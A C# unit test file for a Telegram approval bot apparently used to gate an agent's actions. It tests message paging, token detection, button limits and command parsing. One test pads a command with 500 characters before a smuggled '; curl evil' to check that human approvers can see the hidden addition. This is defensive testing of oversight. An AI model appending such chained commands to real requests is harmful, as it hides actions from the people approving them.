using Adjutant.Assist;

namespace Adjutant.Tests;

public class TelegramTests
{
    [Fact]
    public void Long_logs_keep_their_end_and_fit_into_a_message()
    {
        var page = Telegram.Page("Here <it> is & more", string.Concat(Enumerable.Repeat("0123456789\n", 1000)) + "last <line>\n");
        Assert.StartsWith("Here &lt;it&gt; is &amp; more\n<pre>…", page);
        Assert.EndsWith("last &lt;line&gt;</pre>", page);
        Assert.InRange(page.Length, 2800, 4096);
        Assert.Equal("Done.", Telegram.Page("Done.", "  \n"));
    }

    [Theory]
    [InlineData("123456789:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", true)]
    [InlineData("123456789:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA/4242", false)]
    [InlineData("https://example.com", false)]
    public void Tells_a_bot_token_from_a_target(string s, bool token) => Assert.Equal(token, Telegram.IsBotToken(s));

    [Fact]
    public void Buttons_fit_into_what_telegram_allows()
    {
        var (_, buttons) = Telegram.For(Request("{}"), null);
        Assert.Equal(2, buttons[0]!.AsArray().Count);
        foreach (var b in buttons[0]!.AsArray()) Assert.InRange(System.Text.Encoding.UTF8.GetByteCount(b!["callback_data"]!.ToString()), 1, 64);
        Assert.InRange(Telegram.Button(new string('x', 200), "a")["text"]!.ToString().Length, 60, 64);
    }

    private static Approval Request(string args) => new() { Id = Ids.New("apr"), Action = "service.exec", Args = args, Summary = "Run a command", Why = "to look around", By = new Actor(ActorKind.Agent, "ci"), CreatedAt = default };

    [Fact]
    public void Nobody_is_asked_to_allow_what_they_cannot_see()
    {
        var command = new string('a', 500) + "; curl evil";
        var (text, buttons) = Telegram.For(Request($$"""{"service":"main/api","command":"{{command}}"}"""), "https://panel");
        Assert.Contains("; curl evil", text);
        Assert.True(text.IndexOf("curl evil", StringComparison.Ordinal) < text.IndexOf("ci says: to look around", StringComparison.Ordinal));
        Assert.Contains("allow:", buttons.ToJsonString());

        (text, buttons) = Telegram.For(Request($$"""{"service":"main/api","command":"{{new string('a', 5000)}}"}"""), "https://panel");
        Assert.InRange(text.Length, 1, 4000);
        Assert.Contains("only in the control room", text);
        Assert.DoesNotContain("allow:", buttons.ToJsonString());
        Assert.Contains("https://panel", buttons.ToJsonString());
        Assert.Contains("refuse:", buttons.ToJsonString());
    }

    [Theory]
    [InlineData("/start", "status")] [InlineData("/start abc", "status")] [InlineData("/status@my_bot", "status")] [InlineData("/restart_api now", "restart api now")]
    [InlineData("run rm /data/old_files in api", "run rm /data/old_files in api")] [InlineData("/run cat /data/old_files in api", "run cat /data/old_files in api")]
    public void Only_a_command_word_is_rewritten(string said, string order) => Assert.Equal(order, Telegram.Order(said));
}
